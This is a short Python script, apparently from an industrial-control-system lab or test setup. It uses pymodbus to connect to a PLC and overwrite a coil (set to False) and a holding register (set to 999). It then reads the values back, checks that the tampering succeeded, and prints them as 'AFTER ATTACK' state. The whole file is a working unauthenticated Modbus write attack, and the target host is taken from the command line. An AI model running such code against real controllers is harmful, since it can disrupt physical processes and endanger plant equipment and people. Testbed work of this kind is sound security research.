import sys
from pymodbus.client import ModbusTcpClient

host = sys.argv[1] if len(sys.argv) > 1 else "172.30.0.10"

client = ModbusTcpClient(host, port=5020)
assert client.connect(), "PLC connection failed"

coil = client.write_coil(0, False, slave=1)
register = client.write_register(1, 999, slave=1)

assert not coil.isError(), "Coil write failed"
assert not register.isError(), "Register write failed"

coils = client.read_coils(0, 2, slave=1)
registers = client.read_holding_registers(0, 2, slave=1)

assert not coils.isError()
assert not registers.isError()
assert coils.bits[0] is False
assert registers.registers[1] == 999

print("AFTER ATTACK COILS:", coils.bits[:2])
print("AFTER ATTACK REGISTERS:", registers.registers[:2])

client.close()
